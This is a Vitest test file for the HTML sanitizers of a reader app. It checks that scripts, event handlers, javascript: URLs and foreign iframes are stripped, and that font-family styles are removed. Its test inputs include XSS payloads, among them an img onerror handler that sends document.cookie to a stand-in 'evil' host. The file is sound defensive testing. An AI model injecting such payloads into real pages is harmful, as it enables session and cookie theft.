import { describe, it, expect } from 'vitest';
import { sanitizeChapterHtml, sanitizeReaderHtml } from './sanitize-html';

describe('sanitizeReaderHtml', () => {
	it('strips script tags', () => {
		const out = sanitizeReaderHtml('<p>hi</p><script>fetch("//evil")</script>');
		expect(out).toContain('<p>hi</p>');
		expect(out).not.toContain('<script');
	});

	it('strips event-handler attributes', () => {
		const out = sanitizeReaderHtml('<img src="x" onerror="fetch(\'//evil/\'+document.cookie)">');
		expect(out).not.toContain('onerror');
	});

	it('strips javascript: URLs', () => {
		const out = sanitizeReaderHtml('<a href="javascript:alert(1)">x</a>');
		expect(out).not.toContain('javascript:');
	});

	it('keeps benign article formatting', () => {
		const out = sanitizeReaderHtml('<p>Hello <strong>world</strong></p>');
		expect(out).toContain('<strong>world</strong>');
	});

	it('keeps the YouTube transcript embed iframe', () => {
		const out = sanitizeReaderHtml(
			'<div class="yt-embed"><iframe src="https://www.youtube.com/embed/abc123" allowfullscreen></iframe></div>'
		);
		expect(out).toContain('youtube.com/embed/abc123');
		expect(out).toContain('class="yt-embed"');
	});

	it('drops non-YouTube iframes', () => {
		const out = sanitizeReaderHtml('<iframe src="https://evil.example/frame"></iframe>');
		expect(out).not.toContain('<iframe');
		expect(out).not.toContain('evil.example');
	});

	it('keeps data attributes used by transcript timestamps', () => {
		const out = sanitizeReaderHtml('<span class="t-seg" data-t="0:05">text</span>');
		expect(out).toContain('data-t="0:05"');
	});
});

describe('sanitizeChapterHtml', () => {
	function textOf(html: string): string {
		const template = document.createElement('template');
		template.innerHTML = html;
		return template.content.textContent ?? '';
	}

	it('keeps prose that mentions font-family word for word', () => {
		const html = '<p>To change it, set font-family: Georgia; then reload.</p>';

		expect(textOf(sanitizeChapterHtml(html))).toBe(
			'To change it, set font-family: Georgia; then reload.'
		);
	});

	it('drops font-family from style attributes and keeps the other declarations', () => {
		const out = sanitizeChapterHtml(
			'<p style="font-family: Georgia, serif; margin: 0">a</p><span style="font-family:Courier">b</span>'
		);

		expect(out).not.toContain('font-family');
		expect(out).toContain('margin: 0');
		expect(out).toContain('<span>b</span>');
	});

	it('drops font-family from style elements', () => {
		const out = sanitizeChapterHtml(
			'<p>a</p><style>p { font-family: Georgia; color: red }</style><p>b</p>'
		);

		expect(out).not.toContain('font-family');
		expect(out).toContain('color: red');
	});

	it('leaves the text of the chapter as sanitizing alone leaves it', () => {
		const html =
			'<h2>Notes</h2><p style="font-family: serif">Use font-family: x; or "font-family:y"</p>';

		expect(textOf(sanitizeChapterHtml(html))).toBe(textOf(sanitizeReaderHtml(html)));
	});
});
